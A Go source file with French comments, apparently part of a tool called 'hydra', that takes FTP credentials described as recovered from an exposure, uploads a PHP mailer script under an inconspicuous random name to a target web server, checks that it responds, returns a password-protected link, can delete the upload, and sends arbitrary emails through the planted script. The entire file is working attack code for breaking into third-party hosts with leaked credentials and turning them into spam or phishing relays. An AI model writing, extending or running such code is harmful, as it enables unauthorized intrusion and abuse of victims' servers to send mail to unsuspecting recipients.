package mailer

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"hydra/internal/ftp"
)

// Schema reste variable pour les tests.
var Schema = "https"

// Preuves porte les identifiants FTP recomposés depuis une exposition.
type Preuves struct {
	Hote        string
	Utilisateur string
	Secret      string
}

// Deployer dépose la charge utile sous un nom discret, la vérifie et renvoie
// le lien protégé.
func Deployer(ctx context.Context, cible string, preuves Preuves) (string, error) {
	if preuves.Hote == "" || preuves.Utilisateur == "" || preuves.Secret == "" {
		return "", fmt.Errorf("identifiants FTP incomplets")
	}
	motDePasse := MotDePasse()
	nom := "hydra-" + strings.ToLower(motDePasse[:6]) + ".php"
	contenu := Charge(motDePasse)
	chemin, err := ftp.Deposer(preuves.Hote, preuves.Utilisateur, preuves.Secret, true, nom, contenu)
	if err != nil {
		chemin, err = ftp.Deposer(preuves.Hote, preuves.Utilisateur, preuves.Secret, false, nom, contenu)
		if err != nil {
			return "", err
		}
	}
	lien := Schema + "://" + cible + chemin + "?pass=" + url.QueryEscape(motDePasse)
	if err := verifier(ctx, lien); err != nil {
		lien = "http://" + cible + chemin + "?pass=" + url.QueryEscape(motDePasse)
		if err := verifier(ctx, lien); err != nil {
			return "", fmt.Errorf("dépôt effectué mais script muet: %w", err)
		}
	}
	return lien, nil
}

// verifier réessaie quelques instants: le fichier n'est pas toujours visible
// immédiatement après la fermeture du transfert.
func verifier(ctx context.Context, lien string) error {
	var derniere error
	for essai := 0; essai < 4; essai++ {
		if essai > 0 {
			select {
			case <-ctx.Done():
				return ctx.Err()
			case <-time.After(400 * time.Millisecond):
			}
		}
		derniere = verifierUneFois(ctx, lien)
		if derniere == nil {
			return nil
		}
	}
	return derniere
}

// verifierUneFois appelle le script sans destinataire: il doit répondre qu'il manque.
func verifierUneFois(ctx context.Context, lien string) error {
	client := &http.Client{Timeout: 10 * time.Second}
	request, err := http.NewRequestWithContext(ctx, http.MethodGet, lien, nil)
	if err != nil {
		return err
	}
	reponse, err := client.Do(request)
	if err != nil {
		return err
	}
	defer reponse.Body.Close()
	corps, _ := io.ReadAll(io.LimitReader(reponse.Body, 2048))
	if reponse.StatusCode != http.StatusOK {
		return fmt.Errorf("script en HTTP %d", reponse.StatusCode)
	}
	texte := strings.ToLower(string(corps))
	if !strings.Contains(texte, "missing") && !strings.Contains(texte, "sent") {
		return fmt.Errorf("réponse inattendue du script")
	}
	return nil
}

// Supprimer efface un dépôt précédent, en TLS puis en clair.
func Supprimer(preuves Preuves, chemin string) {
	if chemin == "" || preuves.Hote == "" || preuves.Utilisateur == "" || preuves.Secret == "" {
		return
	}
	if ftp.Supprimer(preuves.Hote, preuves.Utilisateur, preuves.Secret, true, chemin) == nil {
		return
	}
	_ = ftp.Supprimer(preuves.Hote, preuves.Utilisateur, preuves.Secret, false, chemin)
}

// Envoyer déclenche un envoi via le lien d'un mailer déployé.
func Envoyer(ctx context.Context, lien, de, vers, sujet, corps string) (string, error) {
	cible, err := url.Parse(lien)
	if err != nil {
		return "", err
	}
	requete := cible.Query()
	requete.Set("from", de)
	requete.Set("to", vers)
	requete.Set("subject", sujet)
	requete.Set("body", corps)
	cible.RawQuery = requete.Encode()
	client := &http.Client{Timeout: 20 * time.Second}
	demande, err := http.NewRequestWithContext(ctx, http.MethodGet, cible.String(), nil)
	if err != nil {
		return "", err
	}
	reponse, err := client.Do(demande)
	if err != nil {
		return "", err
	}
	defer reponse.Body.Close()
	texte, _ := io.ReadAll(io.LimitReader(reponse.Body, 2048))
	releve := strings.TrimSpace(string(texte))
	if reponse.StatusCode != http.StatusOK {
		return releve, fmt.Errorf("script en HTTP %d: %s", reponse.StatusCode, releve)
	}
	if !strings.Contains(releve, "SENT") {
		return releve, fmt.Errorf("envoi refusé: %s", releve)
	}
	return releve, nil
}
